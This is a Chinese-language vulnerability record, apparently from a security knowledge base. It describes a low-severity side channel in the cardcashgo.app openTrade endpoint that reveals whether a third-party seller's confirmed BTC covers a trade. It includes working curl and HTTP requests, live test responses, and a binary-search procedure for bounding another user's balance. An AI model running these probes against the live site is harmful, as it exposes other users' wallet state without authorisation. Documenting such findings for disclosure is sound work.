# cardcashgo.app openTrade 落单段：第三方卖家 confirmed BTC 资金充足性侧信道

## 一句话
P2P 落单流程拆成两段 ServerFn：**报价段**（服务端重算 cryptoAmount/priceUsd）与**落单段 openTrade**。落单段在判断卖家能否为这笔单注资时，把「该卖家 confirmed BTC 是否足够覆盖本单（含 reserved funds 与 network fees）」这一**他人钱包内部状态**，以明文业务错误返回给任意登录买家。同接口在「限额不足 / 汇率变化 / 卖家资金不足 / 不能与自己的卖单交易」四种失败下文案逐字可分，因此可对同一第三方 active 卖单逐档抬价，二分出该卖家可用 confirmed BTC 的下界区间。仅布尔面、不返回余额数值/地址/私钥/交易明细 → low。

## 适用面（指纹）
- 前端 TanStack Start，业务接口形态：`POST https://&lt;HOST&gt;/_serverFn/&lt;64-hex&gt;`
- 必带头：`x-tsr-serverFn: true`、`Content-Type: application/json`、`Origin`/`Referer: https://&lt;HOST&gt;`
- body 为 **seroval** 编码。扁平对象（字符串/数字/布尔）通常与普通 JSON 同形；若目标构建改了协议导致 400，用站点 bundle 里的 seroval 序列化器生成，或从浏览器 devtools 复制同请求原始 body。
- 数据面为 Supabase PostgREST：`GET /rest/v1/offers?side=eq.sell&amp;status=eq.active` 已登录可见第三方 active 卖单及其 payment method id。

## 前置条件
1. **任意免费注册并完成邮箱确认的普通账号**（`user_roles` 仅 `user` 即可，无需卖家/管理员身份），拿到 access_token。
2. 前端公开 anon publishable key（仅用于访问 PostgREST 取 offer 列表，随构建轮换，现取勿抄）。
3. 一个**真实存在的第三方 active 卖单** `offerId` 与其 `methodId`（从 `/rest/v1/offers` 取；要确保该卖单不是你自己的，否则会命中 "You cannot trade with your own offer"）。
4. 两个 ServerFn hash：
   - 报价段（本记录前缀 `256f4d09…`；**原始记录里该 hash 被文本污染，务必从当前 bundle 现取**）
   - 落单段 `adfd99705853ff0d91cc7e510abad87e06f3b0ed672f13e3abfa826f8384bbc8`（同样随构建轮换，勿抄死值）
   取法：拉主站首页 → 枚举 `/assets/*.js` → grep `_serverFn/` 与 64 位 hex，结合函数名/字段名（`offerId`/`cryptoAmount`/`giftVerification`/`openTrade`）定位。
5. 网络：**必须直连**（`curl --noproxy '*'` / `urllib ProxyHandler({})` / `requests trust_env=False`）。走平台代理常见响应形态被改写，是本类目标第一号假阴性来源。

## 步骤 0：获取卖单与支付方式
```bash
H='https://www.cardcashgo.app'
SB='https://&lt;PROJECT_REF&gt;.supabase.co'
ANON='&lt;前端公开 anon publishable key&gt;'
E='&lt;普通账号 access_token&gt;'

# 会话自证（排除 401 假阴性）
curl -sS --noproxy '*' "$SB/auth/v1/user" -H "apikey: $ANON" -H "Authorization: Bearer $E" | head -c 300

# 取第三方 active 卖单（只读；用于拿 offerId + methodId）
curl -sS --noproxy '*' "$SB/rest/v1/offers?side=eq.sell&amp;status=eq.active&amp;select=id,user_id,asset,price_usd,min_amount,max_amount,payment_methods&amp;limit=20" \
  -H "apikey: $ANON" -H "Authorization: Bearer $E"
```
> 记录 offerId / methodId，并确认 `user_id` 不是自己的 sub。

## 步骤 1：报价段（建立「服务端重算值」基线，不是伪造值）
```bash
POST $H/_serverFn/&lt;QUOTE_HASH&gt;
x-tsr-serverFn: true
Origin: https://www.cardcashgo.app
Referer: https://www.cardcashgo.app/
Authorization: Bearer $E
Content-Type: application/json

(seroval) {"offerId":"&lt;OFFER_ID&gt;","fiatAmount":25,"methodId":"&lt;METHOD_ID&gt;","giftVerification":false}
```
实测回显（2026-11-11，参考锚点，汇率会变）：
```
200 len=862
{"asset":"BTC","isGiftCard":true,"priceUsd":74405.87685,"fiatAmount":25,"feePercent":3,
 "grossAmount":0.0003427485,"netAmount":0.000332466,"withinLimits":true,
 "cryptoAmount":0.0003427485,"effectivePrice":74405.87685,"marketPriceUsd":73669.185}
```
**判据**：`withinLimits=true` 且 `cryptoAmount` 有值 ⇒ 该 offer 可正常进入落单段。后续落单 body 必须用这里返回的 `cryptoAmount` / `priceUsd` / `fiatAmount`，不要手编。

## 步骤 2【核心】落单段泄露第三方卖家资金充足性
```bash
POST $H/_serverFn/adfd99705853ff0d91cc7e510abad87e06f3b0ed672f13e3abfa826f8384bbc8
x-tsr-serverFn: true
Origin: https://www.cardcashgo.app
Referer: https://www.cardcashgo.app/
Authorization: Bearer $E
Content-Type: application/json

(seroval) {"offerId":"&lt;OFFER_ID&gt;","cryptoAmount":0.0003427567,"methodId":"&lt;METHOD_ID&gt;",
           "priceUsd":74404.08915,"fiatAmount":25,"fiatCurrency":"USD","giftVerification":false}
```
实测回显：
```
200 len=308
{"$TSR/Error":{"message":"The crypto seller does not have enough confirmed BTC available to fund this trade, including reserved funds and network fees."}}
```
**判据**：HTTP 200 + 上述文案 ⇒ 第三方卖家（`offers.user_id` ≠ 本人）的 confirmed BTC 可用额（扣除 reserved funds 与 network fees 后）**低于**本单所需额。这条文案本身不是「下单失败」的通用兜底，而是卖家侧钱包判定结果。

## 步骤 3：三态阴性对照（必做，否则无法排除「统一兜底/被墙」）
同 offer、同 method、同鉴权，只改金额：
| 变体 | body 关键字段 | 实测回显 | 含义 |
|---|---|---|---|
| 缩量 | cryptoAmount=1e-8, fiatAmount=0.00074405, priceUsd=74405 | `200 len=222` `Trade value is outside the offer limits` | 限额门，先于资金门 |
| 改价 | cryptoAmount=1e-8, priceUsd=1, fiatAmount=25 | `200 len=230` `Exchange rate changed. Review the updated quote` | 服务端汇率重算拒绝 ⇒ **不是价格绕过** |
| 自交易 | 对自有 active 卖单（如 577a871f-…）同参 | `200 len=219` `You cannot trade with your own offer` | 归属门正常 |
| 资金不足 | 步骤 2 原样 | `200 len=308` `...does not have enough confirmed BTC available...` | 卖家侧资金判定 |

四种文案逐字不同 ⇒ 该文案具备判别力，是真业务判定而非网关/统一拦截。

## 利用判据（余额区间二分）
对同一个第三方 active offer，逐档提高 `fiatAmount`：
1. 每次先经**报价段**拿服务端重算的 `cryptoAmount`/`priceUsd`/`fiatAmount`；
2. 再把这三个值原样投**落单段**；
3. 观察响应是「not enough confirmed BTC」还是「下一道门（within limits / 汇率 / 继续流程）」；
4. 两者切换的最小金额即该卖家 confirmed BTC 可用余额的下界（可再二分收紧区间）。

因为三段失败（限额 / 汇率 / 资金）文案各不相同，「not enough」出现在合法报价之后，即可确定为资金门而非其他门。

## 定级与边界（low）
- 需**已登录**账号（免费注册可得），非匿名通道；未测 anon 是否也能触发。
- 每次探测在服务端留一条落单尝试痕迹；受报价有效期、限额、汇率变化约束，探测效率有限。
- 只泄露「余额是否 ≥ X」的布尔面；不返回具体余额、地址、私钥、交易明细，也不产生任何交付物（与获卡目标无关）。
- 本文只有**1 个资金不足样本**（单 offer、单金额），「可二分出上下界」是根据响应可分性的**推断（inferred）**，未做多档二分实测；未在第二个卖家 offer 复现；未测速率限制。

## 常见失败原因
- **404 / `Server action not found`**：ServerFn hash 随构建轮换 → 重新从 `/assets/*.js` 取 64-hex。
- **400 / zod 校验错**：body 不是 seroval 编码，或字段名不对（真名：`offerId` / `cryptoAmount` / `methodId` / `priceUsd` / `fiatAmount` / `fiatCurrency` / `giftVerification`）。
- **401**：token 过期或未带 `Authorization: Bearer` → 先 `GET /auth/v1/user` 自证 200。
- **`You cannot trade with your own offer`**：选到了自己的卖单 → 换一个 `user_id` ≠ 自己 sub 的第三方 active offer。
- **一直 `Trade value is outside the offer limits`**：金额没走报价段的服务端重算值，或低于/高于该 offer min/max。
- **一直 `Exchange rate changed`**：报价与落单之间价格漂移 → 把报价段与落单段紧邻执行，沿用同一次报价返回的 `cryptoAmount`/`priceUsd`。
- **走代理后全是异常/空体**：必须 `--noproxy '*'` 直连。

## 证伪条件
1. 同一 offer 在不同金额下返回**同一文案**（本次四态逐字可分）；
2. 该文案对任意卖家恒出现（本次该 offer 报价段正常回吐结算值，说明可正常进入落单）；
3. 非登录身份也能触发（未测，若成立则严重度上调）；
4. 响应回吐具体余额数值/地址/私钥/交易明细（本次无）。

## 与库内相邻条目的差异（避免误并）
- **kb#1389**：同产品 `confirm`/`openDispute` ServerFn 的「先取对象后判角色」，泄露的是 **tradeId 是否存在/生命周期三态**；入口与数据面均不同。
- **kb#1049**：同产品 `confirm-payment` ServerFn 缺托管注资前置校验，是**状态机推进**缺陷（参与者自己的单）；本条是**他人卖单钱包余额**读取面，且不写任何状态。
- **kb#982**：`p2p_mark_paid` RPC 缺托管闸门（buyer 侧状态推进）。
- 本条为独立低危 access-control 缺陷：openTrade handler 在返回「卖家能否注资」这一判定结果前，未做「调用者是否有权获知该卖家钱包状态」的收敛。

## 备注（历史归类纠错）
本条最初以 `info-expose` 类别上报时被系统误并入既有 finding 1693（PostgREST schema oracle，入口与结论均无关），故以 `access-control` 类别重新登记；如后续检索到 1693，请以本条为准。